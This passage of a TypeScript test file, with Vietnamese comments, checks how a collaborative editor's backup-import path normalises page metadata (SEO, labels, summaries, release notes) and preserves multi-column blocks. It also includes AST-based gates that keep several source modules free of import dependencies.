    ['khong-hop-le', 'giá trị lạ không nằm trong danh sách'],
    ['DANG_VIET', 'chữ hoa: so khớp là ===, không nới lỏng'],
    [42, 'sai kiểu'],
  ] as const)('trangThaiBai %p về mặc định (vắng mặt) — %s', (trangThaiBai, _viSao) => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], trangThaiBai }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].trangThaiBai).toBeUndefined()
  })

  it('giữ seo hợp lệ, chuẩn hoá lại thành chuỗi JSON gọn', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [
          {
            id: 'p1',
            title: 'Đặc tả',
            blocks: [],
            seo: JSON.stringify({ title: 'Bài', tags: ['a'] }),
          },
        ],
      }),
    )

    expect(state.ok).toBe(true)
    // So CHUỖI, không so qua `parseSeoBai`: parse lọc lại y hệt lúc ghi, nên
    // phép so qua nó không phân biệt được chuỗi thô truyền thẳng với chuỗi đã
    // chuẩn hoá — đo bằng đột biến (`serializeSeoBai(...)` → `source.seo as
    // string`) thì ca này vẫn xanh. Chuỗi canonical mới là thứ đi vào Y.Doc.
    if (state.ok) expect(state.state.pages[0].seo).toBe('{"title":"Bài","tags":["a"]}')
  })

  it('chuẩn hoá bỏ field lạ và giữ đúng thứ tự khoá dù file nhập viết ngược', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{
          id: 'p1',
          title: 'x',
          blocks: [],
          seo: JSON.stringify({ tuKhoa: ['k'], laLam: true, title: 'Bài' }),
        }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].seo).toBe('{"title":"Bài","tuKhoa":["k"]}')
  })

  // WHY: `parseSeoBai` CỐ TÌNH không cắt trần (đường đọc nội bộ từ Y.Doc). Nếu
  // đường NHẬP cũng không cắt, một file backup chỉnh tay đưa được title 100 ký
  // tự thẳng vào Y.Doc, và từ đó panel SEO bị khoá cứng: mọi lượt ghi — kể cả
  // khi người dùng chỉ sửa ô Mô tả — bị `kiemTraSeoBai` chặn với thông điệp
  // trỏ sang ô Tiêu đề. Cùng lý do `normalizeImportedCauHinhCot` ép trần.
  it('ép trần giá trị quá khổ từ file nhập, không để lọt vào Y.Doc', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{
          id: 'p1',
          title: 'x',
          blocks: [],
          seo: JSON.stringify({
            title: 'x'.repeat(TRAN_SEO_TITLE + 30),
            tags: Array.from({ length: TRAN_SEO_MANG + 4 }, (_, i) => `t${i}`),
          }),
        }],
      }),
    )

    expect(state.ok).toBe(true)
    if (!state.ok) return
    const seo = parseSeoBai(state.state.pages[0].seo)
    expect(seo?.title).toHaveLength(TRAN_SEO_TITLE)
    expect(seo?.tags).toHaveLength(TRAN_SEO_MANG)
    expect(kiemTraSeoBai(seo ?? {})).toBeNull()
  })

  it.each([
    [42, 'sai kiểu (không phải string)'],
    ['{oops', 'JSON hỏng'],
    [JSON.stringify({}), 'rỗng ruột'],
    [JSON.stringify({ title: '' }), 'mọi trường rỗng'],
  ] as const)('seo %p bị bỏ, field vắng mặt, không ném — %s', (seo, _viSao) => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], seo }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].seo).toBeUndefined()
  })
})

describe('migratePage đọc dichPhatHanh + ghiChuPhatHanh từ file nhập vào', () => {
  it('giữ mảng đích hợp lệ, bỏ mục hỏng, khử trùng', () => {
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [{ id: 'p1', title: 'x', blocks: [], dichPhatHanh: ['blog-a', 'Hoa', 'blog-a', ''] }],
    }))
    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].dichPhatHanh).toEqual(['blog-a'])
  })

  it.each([
    ['khong-phai-mang', 'chuỗi thay vì mảng'],
    [[], 'mảng rỗng'],
    [['Hoa', 42], 'toàn mục hỏng'],
  ] as const)('dichPhatHanh %p về vắng mặt — %s', (dichPhatHanh, _viSao) => {
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [{ id: 'p1', title: 'x', blocks: [], dichPhatHanh }],
    }))
    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].dichPhatHanh).toBeUndefined()
  })

  it('ghi chú: giữ chuỗi, cắt về 500, rỗng/sai kiểu vắng mặt', () => {
    const dai = 'g'.repeat(TRAN_GHI_CHU_PHAT_HANH + 3)
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [
        { id: 'p1', title: 'x', blocks: [], ghiChuPhatHanh: 'blog-a ✅' },
        { id: 'p2', title: 'y', blocks: [], ghiChuPhatHanh: dai },
        { id: 'p3', title: 'z', blocks: [], ghiChuPhatHanh: '' },
        { id: 'p4', title: 't', blocks: [], ghiChuPhatHanh: 9 },
      ],
    }))
    expect(state.ok).toBe(true)
    if (!state.ok) return
    expect(state.state.pages[0].ghiChuPhatHanh).toBe('blog-a ✅')
    expect(state.state.pages[1].ghiChuPhatHanh).toHaveLength(TRAN_GHI_CHU_PHAT_HANH)
    expect(state.state.pages[2].ghiChuPhatHanh).toBeUndefined()
    expect(state.state.pages[3].ghiChuPhatHanh).toBeUndefined()
  })
})

describe('migratePage đọc tomTat từ file nhập vào', () => {
  it('giữ chuỗi hợp lệ, cắt quá trần, gộp xuống dòng, bỏ rỗng và sai kiểu', () => {
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [
        { id: 'p1', title: 'x', blocks: [], tomTat: 'Một câu.' },
        { id: 'p2', title: 'y', blocks: [], tomTat: 'x'.repeat(TRAN_TOM_TAT + 5) },
        { id: 'p3', title: 'z', blocks: [], tomTat: '   ' },
        { id: 'p4', title: 't', blocks: [], tomTat: 9 },
        { id: 'p5', title: 'u', blocks: [], tomTat: 'a\nb' },
      ],
    }));
    expect(state.ok).toBe(true);
    if (!state.ok) return;
    expect(state.state.pages[0].tomTat).toBe('Một câu.');
    expect(state.state.pages[1].tomTat).toHaveLength(TRAN_TOM_TAT);
    expect(state.state.pages[2].tomTat).toBeUndefined();
    expect(state.state.pages[3].tomTat).toBeUndefined();
    expect(state.state.pages[4].tomTat).toBe('a b');
  });
});

describe('migratePage đọc nhan từ file nhập vào', () => {
  it('giữ nhãn hợp lệ đã chuẩn hoá, bỏ mục hỏng, gộp trùng', () => {
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [{ id: 'p1', title: 'x', blocks: [], nhan: [' Kế  hoạch ', 'kế hoạch', 42, '', 'Blog'] }],
    }));
    expect(state.ok).toBe(true);
    if (state.ok) expect(state.state.pages[0].nhan).toEqual(['Kế hoạch', 'Blog']);
  });

  it.each([
    ['khong-phai-mang', 'chuỗi thay vì mảng'],
    [[], 'mảng rỗng'],
    [['', 7], 'toàn mục hỏng'],
  ] as const)('nhan %p về vắng mặt — %s', (nhan, _viSao) => {
    const state = parseImportedState(JSON.stringify({
      version: CURRENT_VERSION,
      pages: [{ id: 'p1', title: 'x', blocks: [], nhan }],
    }));
    expect(state.ok).toBe(true);
    if (state.ok) expect(state.state.pages[0].nhan).toBeUndefined();
  });
});

// `storage.ts` cố ý KHÔNG import `DANG_ACCENT` từ `src/collab/workspace.ts`:
// tầng persistence không được phụ thuộc ngược lên tầng collab (đường import đó
// kéo yjs vào mọi chỗ chỉ cần parse một file JSON). Cái giá là HAI bản sao của
// cùng một luật — gate này là thứ duy nhất giữ chúng bằng nhau.
describe('hai bản DANG_ACCENT không trôi lệch', () => {
  const SRC_DIR = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');

  it('workspace.ts và storage.ts khai cùng một dạng #rrggbb', () => {
    const doc = (file: string, ten: string) =>
      new RegExp(`const ${ten} = (/[^\n]+/[a-z]*)`).exec(
        readFileSync(path.join(SRC_DIR, file), 'utf-8'),
      )?.[1];

    const a = doc('collab/workspace.ts', 'DANG_ACCENT');
    const b = doc('persistence/storage.ts', 'DANG_ACCENT_IMPORT');

    // Chống xanh rỗng ruột: hai vế cùng `undefined` cũng "bằng nhau".
    expect(a, 'không tìm thấy DANG_ACCENT trong collab/workspace.ts').toBeDefined();
    expect(b, 'không tìm thấy DANG_ACCENT_IMPORT trong persistence/storage.ts').toBeDefined();
    expect(b).toBe(a);
  });
});

// `storage.ts` giờ import GIÁ TRỊ (không type-only) từ `cotModel.ts` —
// `normalizeImportedCauHinhCot`. `storage.ts` nằm trên đồ thị import TĨNH của
// entry (xem comment "hai bản DANG_ACCENT" ngay trên: nó chỉ dám chép lại luật
// thay vì import từ `collab/workspace.ts` chính vì lý do này). `cotModel.ts`
// hôm nay sạch — 0 dòng import, thuần TS — nên an toàn, nhưng "sạch hôm nay"
// không phải bất biến: nếu PR sau lỡ thêm một import (React, prosemirror, ...)
// vào `cotModel.ts` thì thứ đó lọt thẳng vào đường tải ĐẦU TIÊN của app, IM
// LẶNG — không sensor nào khác bắt được. Cùng lớp nợ với "bundle test xanh giả
// — storage.ts kéo prosemirror vào entry" đang treo trong backlog; gate này
// giữ cho lượt vá cauHinhCot không mở lại cùng một cửa. Muốn thêm import vào
// `cotModel.ts` thì phải chuyển hướng phụ thuộc (vd. tách phần cần import ra
// một module khác), KHÔNG được nới gate này.
// `import …` KHÔNG phải dạng duy nhất tạo cạnh phụ thuộc: `export * from '…'`,
// `export * as ns from '…'` và `export { x } from '…'` (re-export) kéo cả cây
// module của specifier đó vào y hệt `import`.
//
// GATE NÀY DÙNG PARSER TS THẬT, KHÔNG QUÉT REGEX THEO DÒNG. Bản regex trước
// khớp từng dòng nên một re-export xuống dòng — `export {` / `Foo,` / `} from
// './x'` — không có dòng nào khớp và gate XANH GIẢ. Đó đúng là dạng Prettier tự
// sinh khi danh sách tên dài, tức nó xảy ra tự nhiên chứ không cần ai cố ý.
// Parser không nhìn thấy "dòng", nên cách xuống dòng hết ảnh hưởng tới kết quả.
//
// Parser cũng xoá luôn nguy cơ DƯƠNG TÍNH GIẢ mà mọi bản regex quét-toàn-văn
// đều dính: chữ `import`/`from '…'` nằm trong chú thích hoặc trong chuỗi ký tự
// không phải node khai báo nên không bao giờ bị tính. Đây không phải rủi ro giả
// định — chính header của `cotModel.ts` có cụm `import type` trong chú thích,
// một regex ngây thơ sẽ đỏ oan ngay tại đó.
//
// KHÔNG dùng `ts.preProcessFile` dù nó gọn hơn hẳn: đã đo, nó BỎ SÓT
// `export * as ns from './x'` (trả về mảng rỗng) — cú pháp ES hợp lệ, tạo phụ
// thuộc thật.
//
// PHỦ: `import` mọi biến thể (mặc định, `{}`, `* as`, `type`, side-effect
// `import './x.css'`), `import()` động, `import x = require('…')`, `require('…')`,
// và mọi `export … from` (`*`, `* as ns`, `{}`, `type {}`).
// KHÔNG bắt, và đúng như vậy: `export function` / `export const` /
// `export interface` / `export type P = …` / `export { A }` không kèm `from` —
// không có specifier nên không tạo cạnh phụ thuộc (cotModel.ts toàn dòng dạng
// này, bắt nhầm là gate tự đỏ trên chính module nó canh); `import.meta.url`
// cũng vậy.
// CÓ bắt `export type { T } from './x'`. Cân nhắc rồi vẫn chọn bắt: nó type-only
// nên bị xoá lúc biên dịch và KHÔNG tạo cạnh runtime, tức bắt nó là thận trọng
// thừa. Nhưng gate này canh "cotModel giữ 0 phụ thuộc" ở tầng NGUỒN, và một
// re-export kiểu vẫn buộc file vào module khác; loại trừ nó chỉ để nới gate.
/** Mọi specifier module mà `nguon` phụ thuộc vào, đọc từ AST TypeScript. */
function timPhuThuocModule(nguon: string): string[] {
  const sf = ts.createSourceFile('cotModel.ts', nguon, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const ra: string[] = [];
  const ghi = (node: ts.Node | undefined, nhan: string) =>
    ra.push(`${nhan} ${node && ts.isStringLiteralLike(node) ? node.text : '?'}`);

  const di = (node: ts.Node) => {
    if (ts.isImportDeclaration(node)) ghi(node.moduleSpecifier, 'import');
    else if (ts.isExportDeclaration(node) && node.moduleSpecifier)
      ghi(node.moduleSpecifier, 'export…from');
    else if (ts.isImportEqualsDeclaration(node) && ts.isExternalModuleReference(node.moduleReference))
      ghi(node.moduleReference.expression, 'import=require');
    else if (ts.isCallExpression(node) && node.arguments.length > 0) {
      const laDong = node.expression.kind === ts.SyntaxKind.ImportKeyword;
      const laRequire = ts.isIdentifier(node.expression) && node.expression.text === 'require';
      if (laDong || laRequire) ghi(node.arguments[0], laDong ? 'import()' : 'require()');
    }
    ts.forEachChild(node, di);
  };

  ts.forEachChild(sf, di);
  return ra;
}

describe('cotModel.ts phải giữ 0 phụ thuộc (storage.ts nằm trên đồ thị entry)', () => {
  const NGUON_COT_MODEL = readFileSync(
    path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'blocknote/cot/cotModel.ts'),
    'utf-8',
  );

  it('không có import hay export…from nào trong cotModel.ts', () => {
    const phuThuoc = timPhuThuocModule(NGUON_COT_MODEL);
    expect(
      phuThuoc,
      `cotModel.ts có phụ thuộc module: ${phuThuoc.join(' | ')} — storage.ts nằm trên đồ thị entry, đừng nới gate này`,
    ).toEqual([]);
  });

  // Chống xanh rỗng ruột: `createSourceFile` khoan dung với lỗi cú pháp, nên một
  // file đọc hỏng vẫn cho AST nghèo nàn và ca trên vẫn xanh. Ca này chứng minh
  // parser thật sự thấy nội dung của file trước khi tin vào mảng rỗng kia.
  it('gate đọc được nội dung thật của cotModel.ts, không phải đang mù', () => {
    const sf = ts.createSourceFile(
      'cotModel.ts',
      NGUON_COT_MODEL,
      ts.ScriptTarget.Latest,
      true,
      ts.ScriptKind.TS,
    );
    const tenHam = sf.statements.filter(ts.isFunctionDeclaration).map((s) => s.name?.text);
    expect(tenHam).toContain('parseCauHinhCot');
  });

  // Răng của gate được kiểm ở MỖI lần chạy, không chỉ bằng một lượt đột biến tay:
  // mười dạng phải bắt và mười dạng không được bắt nhầm.
  const PHAI_BAT: Array<[string, string]> = [
    ['import mặc định', "import x from './a'"],
    ['import type', "import type { T } from './a'"],
    ['import side-effect', "import './a.css'"],
    ['import xuống dòng', "import {\n  A,\n  B,\n} from './a'"],
    ['import động', "const m = import('./a')"],
    ['export * from', "export * from './a'"],
    ['export * as ns from', "export * as ns from './a'"],
    ['export {} from một dòng', "export { A } from './a'"],
    ['export {} from XUỐNG DÒNG (dạng Prettier tự sinh)', "export {\n  Foo,\n  Bar,\n} from './other'"],
    ['export type {} from', "export type { T } from './a'"],
  ];

  const KHONG_DUOC_BAT: Array<[string, string]> = [
    ['export function', 'export function f() { return 1 }'],
    ['export const', 'export const c = 1'],
    ['export interface', 'export interface I { a: string }'],
    ['export type alias', "export type PhepLuat = 'rong' | 'oLoi'"],
    ['export {} không kèm from', 'const A = 1\nexport { A }'],
    ['import.meta.url', 'const u = import.meta.url'],
    ['chữ import/from trong chú thích', "// import type { T } from './collab'\nexport const c = 1"],
    ['chữ import/from trong chuỗi ký tự', 'export const s = "lấy from \'./x\' rồi import y"'],
    ['Array.from', "export const a = Array.from('x')"],
    ['regex chứa dấu nháy', "export const r = /['\"]/g"],
  ];

  for (const [ten, nguon] of PHAI_BAT) {
    it(`bắt được: ${ten}`, () => {
      expect(timPhuThuocModule(nguon)).not.toEqual([]);
    });
  }

  for (const [ten, nguon] of KHONG_DUOC_BAT) {
    it(`không bắt nhầm: ${ten}`, () => {
      expect(timPhuThuocModule(nguon)).toEqual([]);
    });
  }
});

// Cùng gate, cùng lý do, file thứ hai: `storage.ts` value-import
// `collab/baiBlog.ts` (không phải `import type`), nên baiBlog.ts nằm trên đồ
// thị entry y như cotModel.ts.
//
// Vì sao file này ĐÁNG LO HƠN cotModel.ts: nó nằm trong `src/collab/`, thư mục
// mà gần như mọi file khác đều `import * as Y from 'yjs'`. Thêm một helper đọc
// `Y.Map` vào baiBlog.ts là thay đổi hoàn toàn tự nhiên trong ngữ cảnh thư mục
// đó — và nó kéo yjs thẳng vào đường tải ĐẦU TIÊN của app, im lặng. Muốn thêm
// import vào baiBlog.ts thì chuyển hướng phụ thuộc (đưa helper sang
// workspace.ts, nơi đã có yjs), KHÔNG được nới gate này.
describe('baiBlog.ts phải giữ 0 phụ thuộc (storage.ts value-import nó)', () => {
  const NGUON_BAI_BLOG = readFileSync(
    path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'collab/baiBlog.ts'),
    'utf-8',
  );

  it('không có import hay export…from nào trong baiBlog.ts', () => {
    const phuThuoc = timPhuThuocModule(NGUON_BAI_BLOG);
    expect(
      phuThuoc,
      `baiBlog.ts có phụ thuộc module: ${phuThuoc.join(' | ')} — storage.ts nằm trên đồ thị entry, đừng nới gate này`,
    ).toEqual([]);
  });

  // Chống xanh rỗng ruột, cùng lý do với ca song sinh của cotModel.ts ngay
  // trên: chứng minh parser thật sự đọc được nội dung file trước khi tin vào
  // mảng rỗng kia.
  it('gate đọc được nội dung thật của baiBlog.ts, không phải đang mù', () => {
    const sf = ts.createSourceFile(
      'baiBlog.ts',
      NGUON_BAI_BLOG,
      ts.ScriptTarget.Latest,
      true,
      ts.ScriptKind.TS,
    );
    const tenHam = sf.statements.filter(ts.isFunctionDeclaration).map((s) => s.name?.text);
    expect(tenHam).toContain('parseSeoBai');
  });
});

// Gate song sinh, cùng lý do: `storage.ts` value-import `collab/tomTat.ts`
// (dòng tóm tắt của LLM Wiki W3).
describe('tomTat.ts phải giữ 0 phụ thuộc (storage.ts value-import nó)', () => {
  const NGUON_TOM_TAT = readFileSync(
    path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'collab/tomTat.ts'),
    'utf-8',
  );

  it('không có import hay export…from nào trong tomTat.ts', () => {
    const phuThuoc = timPhuThuocModule(NGUON_TOM_TAT);
    expect(
      phuThuoc,
      `tomTat.ts có phụ thuộc module: ${phuThuoc.join(' | ')} — storage.ts nằm trên đồ thị entry, đừng nới gate này`,
    ).toEqual([]);
  });

  it('gate đọc được nội dung thật của tomTat.ts, không phải đang mù', () => {
    const sf = ts.createSourceFile('tomTat.ts', NGUON_TOM_TAT, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
    const tenHam = sf.statements.filter(ts.isFunctionDeclaration).map((s) => s.name?.text);
    expect(tenHam).toContain('chuanHoaTomTat');
  });
});

// File thứ ba trên cùng đồ thị, cùng lý do: `storage.ts` value-import
// `collab/nhan.ts` (chuẩn hoá nhãn ở đường nhập file).
describe('nhan.ts phải giữ 0 phụ thuộc (storage.ts value-import nó)', () => {
  const NGUON_NHAN = readFileSync(
    path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'collab/nhan.ts'),
    'utf-8',
  );

  it('không có import hay export…from nào trong nhan.ts', () => {
    const phuThuoc = timPhuThuocModule(NGUON_NHAN);
    expect(
      phuThuoc,
      `nhan.ts có phụ thuộc module: ${phuThuoc.join(' | ')} — storage.ts nằm trên đồ thị entry, đừng nới gate này`,
    ).toEqual([]);
  });

  it('gate đọc được nội dung thật của nhan.ts, không phải đang mù', () => {
    const sf = ts.createSourceFile('nhan.ts', NGUON_NHAN, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
    const tenHam = sf.statements.filter(ts.isFunctionDeclaration).map((s) => s.name?.text);
    expect(tenHam).toContain('chuanHoaNhan');
  });
});

// Vế "được công nhận là block type hợp lệ" KHÔNG cần liệt kê tay ở đây: ca
// `isKnownV2BlockType` > "công nhận MỌI block type có trong schema thật của app"
// đã suy thẳng từ `schema.blockSchema`, nên mọi block mới tự được phủ. Chép một
// danh sách tay bên cạnh nó chỉ tạo bản sao thứ hai để trôi lệch.
//
// Thứ gate đó KHÔNG phủ, và là chỗ block mới thật sự dễ vấp:
describe('block trình bày tài liệu qua đường nhập file', () => {
  it('callout KHÔNG bị tiêm prop `source`', () => {
    // `normalizeCustomSourceProps` chỉ được chạm mermaid/chart. Bốn block
    // template đã một lần bị tiêm `source: ''` vì lọt vào nhánh đó.
    const block = { id: 'b1', type: 'callout', props: { tone: 'ok' }, content: [], children: [] };
    const ketQua = migrateBlockV1ToV2(block) as unknown as { props: Record<string, unknown> };

    expect(ketQua).toBe(block);
    expect(ketQua.props.source).toBeUndefined();
  });
});

describe('lưới hai cột qua đường nhập file', () => {
  it.each(['columnList', 'column'] as const)(
    '%s (block của gói multi-column) đi qua nguyên vẹn, KHÔNG bị bọc thành paragraph',
    (type) => {
      // Hai type này đến từ thư viện chứ không phải app tự viết, nên rất dễ bị
      // quên khỏi `APP_CUSTOM_BLOCK_TYPES`. Hậu quả: nhập một backup có bố cục
      // hai cột thì cả lưới thành paragraph — mất sạch nội dung, im lặng.
      const block = { id: 'b1', type, props: {}, children: [] };
      expect(migrateBlockV1ToV2(block)).toBe(block);
    },
  );

  it('cây hai cột LỒNG NHAU giữ nguyên cả con lẫn cháu', () => {
    // `column` là block CHỨA CON, và `passThroughV2Block` cố ý DỰNG LẠI mọi
    // block có con để đệ quy lọc từng tầng — nên ở đây phải so NỘI DUNG
    // (`toEqual`), không so tham chiếu như hai ca trên. Thứ đang khoá là: một
    // type lạ nằm sâu trong `children` cũng phải được nhận, nếu không cả cột bị
    // bọc thành paragraph và chữ trong đó biến mất, không lỗi nào báo.
    const cay = {
      id: 'cl',
      type: 'columnList',
      props: {},
      children: [
        {
          id: 'c1',
          type: 'column',
          props: { width: 1 },
          children: [
            {
              id: 'p1',
              type: 'paragraph',
              props: {},
              content: [{ type: 'text', text: 'Front-end', styles: {} }],
              children: [],
            },
          ],
        },
      ],
    };

    const ketQua = migrateBlockV1ToV2(cay) as unknown as typeof cay;

    expect(ketQua).toEqual(cay);
    // Chống xanh rỗng ruột: khẳng định thẳng rằng cột KHÔNG bị hạ thành
    // paragraph và chữ bên trong nó còn nguyên.
    expect(ketQua.children[0].type).toBe('column');
    expect(ketQua.children[0].children[0].content[0].text).toBe('Front-end');
  });
});
